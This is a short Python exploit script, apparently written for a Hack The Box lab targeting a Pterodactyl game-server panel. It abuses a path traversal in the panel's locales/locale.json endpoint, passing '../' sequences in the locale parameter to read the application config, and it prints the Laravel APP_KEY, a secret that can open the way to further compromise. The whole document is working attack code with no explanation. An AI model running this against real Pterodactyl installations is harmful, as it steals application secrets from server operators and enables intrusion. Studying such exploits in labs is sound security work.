import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

host = "http://panel.pterodactyl.htb/"
level = 3
path_key = "../" * level + "pterodactyl"
url = f"{host}locales/locale.json?locale={path_key}&namespace=config/app"

r = requests.get(url, verify=False)
data = r.json()
app_key = data[path_key]["config/app"]["key"]
print(f"APP_KEY: {app_key}")